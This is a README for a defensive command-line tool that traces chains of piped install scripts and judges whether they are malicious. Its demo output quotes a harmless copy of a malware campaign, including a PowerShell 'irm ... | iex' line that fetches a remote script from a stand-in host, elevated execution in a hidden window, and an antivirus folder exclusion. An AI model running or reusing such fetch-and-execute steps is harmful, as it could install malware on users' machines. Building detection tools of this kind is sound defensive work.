<div align="center">

# whatwillrun

**See what will really run before you paste a command.**

[![PyPI](https://img.shields.io/pypi/v/whatwillrun)](https://pypi.org/project/whatwillrun/) [![Python](https://img.shields.io/pypi/pyversions/whatwillrun)](https://pypi.org/project/whatwillrun/) [![CI](https://github.com/a12-shift/whatwillrun/actions/workflows/ci.yml/badge.svg)](https://github.com/a12-shift/whatwillrun/actions/workflows/ci.yml) [![License: MIT](https://img.shields.io/badge/license-MIT-blue)](LICENSE)

[Install](#install) · [Usage](#usage) · [What it catches](#what-it-catches) · [Accuracy](#accuracy) · [Limits](#limits) · [Privacy](#privacy) · [Français](README.fr.md)

<picture>
  <source media="(max-width: 600px)" srcset="docs/demo-phone.svg">
  <img src="docs/demo.svg" width="100%" alt="The camera falls into the command irm https://setup.example/ps | iex. Inside the address there is an encrypted PowerShell script, which hides a second one, which starts update.ps1 as administrator in a hidden window. That script is encrypted too: it tells the antivirus to ignore a folder and unpacks 1.exe there, a program unknown to VirusTotal. A STOP sign covers the screen, then the seven steps and four reasons are listed.">
</picture>

<sub>A harmless copy of a real campaign, spread by fake GitHub projects. The site does not exist and the programs are a few zeros.</sub>

</div>

`irm … | iex` and `curl … | sh` run a script that you have not read. That script often fetches another one, which fetches a program. whatwillrun follows the whole chain without running any of it, shows you each step and where it comes from, then answers **STOP**, **CHECK FIRST** or **NOTHING FOUND**.

- Reads PowerShell, sh, bash and batch files the way the real interpreter would, on an imaginary computer.
- Opens code hidden in base64, gzip, XOR or AES, and commands cut in pieces to escape a search.
- Takes a command, an address, a GitHub project, a file or a SHA-256 fingerprint.
- Lists what it could not check, and never says "safe".
- Works on Windows, macOS and Linux, in English and French. You need no account and no key.

## Install

With [uv](https://docs.astral.sh/uv/) or [pipx](https://pipx.pypa.io/), and Python 3.11 or later:

```sh
uv tool install whatwillrun
```

```sh
pipx install whatwillrun
```

To try it once without installing it, type `uvx whatwillrun`.

## Usage

Put the command between quotes:

```console
$ whatwillrun "curl -fsSL https://bun.sh/install | bash"
Reading the addresses found here. Their owners can see that somebody is looking (--offline to avoid it).
NOTHING FOUND. I followed every step and nothing stood out.

What will run
   1. your command
   2.   install (shell script)  7.6 KB
        https://bun.sh/install
   3.     bun (program)         80 MB, in bun-linux-x64.zip
          https://github.com/oven-sh/bun/releases/latest/download/bun-linux-x64.zip
      2 more step(s) in code that this command would not reach

Where it comes from
  - bun.sh
  - oven-sh/bun: 97 554 stars, created in 2021, owner with 3 869 followers

Not checked
  - bun: I neither opened nor ran it. I only compared its fingerprint.
  - VirusTotal was not asked: set VT_API_KEY (free) to compare fingerprints.

What to do
  This is not a guarantee: check that the address is the one of the project that you want.
```

With a command that you do not trust, type `whatwillrun` alone and paste the command when it asks. Nothing in it can reach your terminal that way. If you forget the quotes, your terminal runs what comes after the `|`.

<details>
<summary>What a STOP looks like: the whole answer to the command in the animation</summary>

```text
STOP. Do not run this.

What will run
   1. your command
   2.   ps (PowerShell script)                 824 B
        https://setup.example/ps
   3.     PowerShell script hidden inside      185 B
   4.       update.ps1 (PowerShell script)     as administrator, in a hidden window, 848 B
            https://setup.example/encrypted/update.ps1
   5.         PowerShell script hidden inside  522 B
   6.           7za.exe (program)              102 B, unknown to VirusTotal
                https://setup.example/encrypted/7za.exe
   7.           1.exe (program)                214 B, unknown to VirusTotal, in 1.zip
                https://setup.example/encrypted/1.zip

Why
  - contains encrypted code, with its key, that is decrypted and run (step 2, line 1)
      Start-Process powershell -Verb RunAs -WindowStyle Hidden -ArgumentList '-NoProfile', '-Command', 'irm -Uri "https://setup.example/encrypted/update.ps1" -UserAg…
  - tells the antivirus to ignore a folder, then runs a program from it (step 5, line 8)
      C:\Users\user\AppData\Local\Temp\svc_<?>\7za.exe
  - runs in a hidden window (step 3, line 1)
      irm -Uri "https://setup.example/encrypted/update.ps1" -UserAgent "ai powershell" | iex
  - opens an archive whose password is written in the script, which blinds the antivirus (step 5, line 8)
      https://setup.example/encrypted/1.zip (1)

Good to know
  - asks for administrator rights (step 3, line 1)
      irm -Uri "https://setup.example/encrypted/update.ps1" -UserAgent "ai powershell" | iex

Where it comes from
  - setup.example

Not checked
  - 6. 7za.exe: I neither opened nor ran it, and nobody vouches for it: https://www.virustotal.com/gui/file/49b33cab77937532fd45e7ad1f43b30522bd249b12bd7206c0f6377416ba4dbe
  - 7. 1.exe: the archive is protected or of a kind that I do not open

What to do
  Close the page that gave you this. Already ran it? Type: whatwillrun --infected
```

</details>

It also takes an address, a GitHub project or a file:

```sh
whatwillrun https://example.com/install.sh
whatwillrun astral-sh/uv
whatwillrun ./setup.ps1
```

### The three answers

| Answer | Exit code | Meaning |
|---|:-:|---|
| STOP | 2 | It does something that an ordinary installer has no reason to do. |
| CHECK FIRST | 1 | One thing is odd, or a step could not be followed. The answer says which. |
| NOTHING FOUND | 0 | Every step was followed or recognised, and nothing stood out. This is not a guarantee. |

Exit code 3 means that the check itself failed.

### Options

| Option | What it does |
|---|---|
| `--deep` | Looks for the reason of an alarm (see below) |
| `--infected` | Tells you what to do if you already ran the command |
| `--json` | Prints the full report as JSON |
| `--offline` | Reads the text only and contacts nobody |
| `--lang en`, `--lang fr` | Chooses the language of the answer |
| `--shell powershell`, `shell` or `batch` | Corrects the language of the command when the guess is wrong |

### Is it a false alarm?

Antivirus engines often report honest tools. `--deep` checks whether the big engines agree, whether the name they give is the name of the project itself, and whether the file was published by the account that published the older versions.

```sh
whatwillrun --deep SpecterOps/SharpHound
```

If all of this explains the alarm, STOP becomes CHECK FIRST, with the explanation. It never becomes NOTHING FOUND. What is written in a script, such as an antivirus turned off or passwords stolen, is never excused, whoever wrote it. Neither a valid signature nor a sandbox that says "harmless" counts in its favour, because I measured that malware has them too.

### Optional keys

All three are free, and are read from the environment.

| Variable | What it adds |
|---|---|
| `VT_API_KEY` | What the antivirus engines of [VirusTotal](https://docs.virustotal.com/docs/please-give-me-an-api-key) say about a program |
| `ABUSECH_AUTH_KEY` | The malware collection of [MalwareBazaar](https://auth.abuse.ch/), for a non-commercial use only |
| `GITHUB_TOKEN` | More than 60 questions an hour to GitHub |

## What it catches

| | For example |
|---|---|
| Hidden code | encrypted with its key next to it, kept in a picture, sent by a DNS server, loaded in memory only |
| Antivirus evasion | antivirus turned off, a program run from a folder that it was told to ignore, an archive whose password is in the script |
| Lures | fake captchas that ask for "Windows + R" (ClickFix), site names with look-alike letters, a page that shows something else to browsers |
| Theft | passwords, keys or wallets read and sent away, keyboard recorded, fake password window |
| Control | remote control session, SSH key added for later, program that starts with the computer |
| Damage | disk, backups or system folders erased |
| Bad reputation | known malware, GitHub account without any history, signature taken back by its issuer |

The strongest signals give STOP on their own. The others need two of different kinds, because some honest installers do one of these things. The full list is in [docs/signals.md](docs/signals.md).

## How it works

1. It removes what hides the text, such as invisible characters and letters of another alphabet.
2. It reads the script and works out the variables, the conditions, the functions and what `sed`, `grep` or `awk` would print.
3. It fetches what the script would have fetched, opens it if it is encoded or compressed, and starts again with it.
4. It compares the fingerprint of each program with VirusTotal, MalwareBazaar or the free register of Team Cymru. If nobody knows the program, it looks in the catalogue of winget for the same file, or for the place where its publisher puts its programs.
5. It weighs the signals and the missing parts. A step that it could not follow forbids NOTHING FOUND.

The tool has no code that can start a program or write a file, and a test checks it.

## Accuracy

These are first tries, on commands and files that the tool had never met. It received only the fingerprint of the programs and of the malware:

| | Number | STOP | CHECK FIRST | NOTHING FOUND |
|---|--:|--:|--:|--:|
| Install commands of known projects | 62 | 1 | 19 | 42 |
| Official programs, with keys | 115 | 2 | 39 | 74 |
| Official Windows installers, without a key | 100 | 0 | 42 | 58 |
| Harmless copies of known attacks | 55 | 11 | 34 | 10 |
| Published malware, with keys | 135 | 71 | 63 | 1 |
| Malware of the last two days, without a key | 100 | 7 | 93 | 0 |

Its mistakes were a false alarm on winutil, three installers declared NOTHING FOUND although it had missed a step, and eleven traps that it did not see. I corrected those. On the same lists, nothing malicious gets NOTHING FOUND any more, and two official programs that many antivirus engines report still get STOP. Those corrected results are flattering, so expect the ones above from a script that the tool has never met.

When nobody knows a program yet, CHECK FIRST is the best answer that you can get.

The method, the corrected results and every mistake are in [docs/measures.md](docs/measures.md). To measure the attacks again, clone the project and run `uv run python bench/run.py attacks`. It asks nothing to any site and takes a second.

## Limits

- It does not open programs. If the only thing wrong is inside a new `.exe`, you get "unknown to VirusTotal", which is a reason to wait, and no more.
- It names npm, pip, winget and Docker packages without opening them.
- In Python, JavaScript and VBScript, it only searches for known signs.
- It trusts the site of a publisher that winget has known for a year. If that site was hacked this morning, the new file looks normal. The answer says so.
- It does not recognise every copy of a known project. `--deep` warns you when a project takes the name of a much better known one, but a copy can choose another name.
- A site can send one page to the tool and another one to you. The tool asks twice, as the command and as a browser, and tells you when the answers differ, but a careful attacker can still choose by country or by hour.

## Privacy

There are no statistics, and nothing is written on your disk. VirusTotal, MalwareBazaar and Team Cymru receive fingerprints, never files. The sites of the command are really contacted, so the owner of a trap can see that somebody looked at it. `--offline` contacts nobody.

<details>
<summary>Who is contacted, with what, and when</summary>

| Who | What they receive | When |
|---|---|---|
| The sites written in the command and its scripts | An ordinary request, with your IP address and the name of the program that would ask for it (PowerShell, curl, a browser) | Always, except with `--offline` |
| GitHub | The names of the projects met on the way. With `--deep`, a search for projects of the same name | Same |
| VirusTotal | Fingerprints, never files | Only if you set `VT_API_KEY` |
| [MalwareBazaar](https://bazaar.abuse.ch/), a collection of malware | Fingerprints of programs, never files | Only if you set `ABUSECH_AUTH_KEY`, when VirusTotal has not already recognised a malware |
| [Team Cymru](https://hash.cymru.com/), through the DNS of Cloudflare | Fingerprints of programs, never files | When VirusTotal has no key, no answer left for today or has never seen the file |
| [winget](https://github.com/microsoft/winget-pkgs), the catalogue of Microsoft | A download of its index (4 MB), then the pages of up to four packages with a similar name. GitHub is asked how old a package is | When no engine reports a program and nobody vouches for it |

</details>

## Claude Code plugin

The repository is also a plugin. It tells Claude to check a command before suggesting that you run it, and when you ask "can I install this?". Claude may make the answer stricter, never softer.

```text
/plugin marketplace add a12-shift/whatwillrun
/plugin install whatwillrun@whatwillrun
```

## Related projects

I looked for a tool that took any command and followed it to the end, and did not find one. These do neighbouring jobs:

- [GuardDog](https://github.com/DataDog/guarddog) looks inside PyPI and npm packages.
- [SkillSpector](https://github.com/NVIDIA/SkillSpector), [agent-scan](https://github.com/snyk/agent-scan), [skill-scanner](https://github.com/cisco-ai-defense/skill-scanner) and [repo-forensics](https://github.com/alexgreensh/repo-forensics) read agent skills and MCP servers.
- [lurecheck](https://github.com/sadougu/lurecheck) recognises fake GitHub projects.
- [aeppo](https://github.com/emanuellzoe/aeppo) examines a project before you open it, and what is already installed.

## Contributing

A wrong answer is the most useful thing you can send me: [open an issue](https://github.com/a12-shift/whatwillrun/issues/new/choose) with the command. [CONTRIBUTING.md](CONTRIBUTING.md) explains how to set up the project and how the code is organised. If you found a way to fool the tool, read [SECURITY.md](SECURITY.md) first.

## License

[MIT](LICENSE). The pictures use the font JetBrains Mono, under the [Open Font License](docs/font-license.txt).
